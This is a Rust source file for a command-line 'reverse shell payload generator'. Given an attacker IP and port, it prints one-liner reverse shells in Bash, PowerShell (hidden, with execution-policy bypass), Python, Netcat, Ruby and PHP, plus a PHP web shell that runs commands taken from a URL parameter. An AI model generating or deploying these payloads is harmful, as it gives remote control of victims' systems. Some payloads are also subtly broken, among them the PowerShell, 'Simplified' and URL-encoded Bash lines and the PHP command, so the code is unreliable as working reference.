use clap::{Parser, Subcommand};

#[derive(Parser)]
#[command(name = "shellspawner")]
#[command(about = "Reverse shell payload generator", long_about = None)]
pub struct Cli {
    #[command(subcommand)]
    pub command: Commands,
}

#[derive(Subcommand)]
pub enum Commands {
    /// Generate Bash reverse shells
    Bash {
        /// Attacker IP
        #[arg(short, long)]
        ip: String,
        /// Attacker Port
        #[arg(short, long, default_value = "4444")]
        port: u16,
    },
    /// Generate PowerShell reverse shells
    Powershell {
        /// Attacker IP
        #[arg(short, long)]
        ip: String,
        /// Attacker Port
        #[arg(short, long, default_value = "4444")]
        port: u16,
    },
    /// Generate Python reverse shells
    Python {
        /// Attacker IP
        #[arg(short, long)]
        ip: String,
        /// Attacker Port
        #[arg(short, long, default_value = "4444")]
        port: u16,
    },
    /// Generate Netcat reverse shells
    Netcat {
        /// Attacker IP
        #[arg(short, long)]
        ip: String,
        /// Attacker Port
        #[arg(short, long, default_value = "4444")]
        port: u16,
    },
    /// Generate Ruby reverse shells
    Ruby {
        /// Attacker IP
        #[arg(short, long)]
        ip: String,
        /// Attacker Port
        #[arg(short, long, default_value = "4444")]
        port: u16,
    },
    /// Generate PHP reverse shells
    Php {
        /// Attacker IP
        #[arg(short, long)]
        ip: String,
        /// Attacker Port
        #[arg(short, long, default_value = "4444")]
        port: u16,
    },
    /// Generate all shells for a target
    All {
        /// Attacker IP
        #[arg(short, long)]
        ip: String,
        /// Attacker Port
        #[arg(short, long, default_value = "4444")]
        port: u16,
    },
}

fn main() {
    let cli = Cli::parse();
    
    match cli.command {
        Commands::Bash { ip, port } => {
            println!("🐚 Bash Reverse Shell:\n");
            println!("   bash -i >& /dev/tcp/{}/{} 0>&1", ip, port);
            println!("   bash -c 'bash -i >& /dev/tcp/{}/{} 0>&1'", ip, port);
            println!();
            println!("   One-liner (URL encoded):");
            println!("   bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F{}%2F{}%200%3E%1", ip, port);
        }
        
        Commands::Powershell { ip, port } => {
            println!("🪟 PowerShell Reverse Shell:\n");
            println!("   powershell -NoP -NonI -W Hidden -Exec Bypass -Command \"New-Object System.Net.Sockets.TCPClient('{}',{});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{{0}};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){{;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length)}}\"", ip, port);
            println!();
            println!("   Simplified:");
            println!("   powershell -e \"{{}}' | . {{[System.Diagnostics.Process]::Start('cmd','/c {}:{}')}}\"", ip, port);
        }
        
        Commands::Python { ip, port } => {
            println!("🐍 Python Reverse Shell:\n");
            println!("python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{}\",{}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);p=subprocess.call([\"/bin/sh\",\"-i\"]);'", ip, port);
            println!();
            println!("   Python3:");
            println!("python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{}\",{}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"]);'", ip, port);
        }
        
        Commands::Netcat { ip, port } => {
            println!("🔌 Netcat Reverse Shell:\n");
            println!("   nc -e /bin/sh {} {}", ip, port);
            println!("   nc -e /bin/bash {} {}", ip, port);
            println!();
            println!("   Without -e (legacy):");
            println!("   rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {} {} >/tmp/f", ip, port);
        }
        
        Commands::Ruby { ip, port } => {
            println!("💎 Ruby Reverse Shell:\n");
            println!("ruby -rsocket -e 'f=TCPSocket.new(\"{}\",{});while cmd=f.gets;IO.popen(cmd,\"r\"){{|io|f.write io.read}}end'", ip, port);
        }
        
        Commands::Php { ip, port } => {
            println!("🐘 PHP Reverse Shell:\n");
            println!("php -r '$s=fsockopen(\"{}\",{});$proc=proc_open(\"/bin/sh -i\",0,$pipes,$pipes);stream_set_blocking($pipes[0],0);stream_set_blocking($pipes[1],0);while(!feof($pipes[1])){{echo fgets($pipes[1]);fwrite($pipes[0],fgets($s));}};' &", ip, port);
            println!();
            println!("   Web shell:");
            println!("   <?php system($_GET['cmd']); ?>");
        }
        
        Commands::All { ip, port } => {
            println!("🔥 ALL REVERSE SHELLS for {}:{}\n", ip, port);
            
            println!("=== BASH ===");
            println!("bash -i >& /dev/tcp/{}/{} 0>&1", ip, port);
            
            println!("\n=== POWERSHELL ===");
            println!("powershell -NoP -NonI -W Hidden -Exec Bypass -Command \"New-Object System.Net.Sockets.TCPClient('{}',{});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{{0}};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){{;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length)}}\"", ip, port);
            
            println!("\n=== PYTHON ===");
            println!("python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{}\",{}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);p=subprocess.call([\"/bin/sh\",\"-i\"]);'", ip, port);
            
            println!("\n=== NETCAT ===");
            println!("nc -e /bin/sh {} {}", ip, port);
            
            println!("\n=== RUBY ===");
            println!("ruby -rsocket -e 'f=TCPSocket.new(\"{}\",{});while cmd=f.gets;IO.popen(cmd,\"r\"){{|io|f.write io.read}}end'", ip, port);
            
            println!("\n=== PHP ===");
            println!("php -r '$s=fsockopen(\"{}\",{});$proc=proc_open(\"/bin/sh -i\",0,$pipes,$pipes);stream_set_blocking($pipes[0],0);stream_set_blocking($pipes[1],0);while(!feof($pipes[1])){{echo fgets($pipes[1]);fwrite($pipes[0],fgets($s));}};'", ip, port);
        }
    }
}
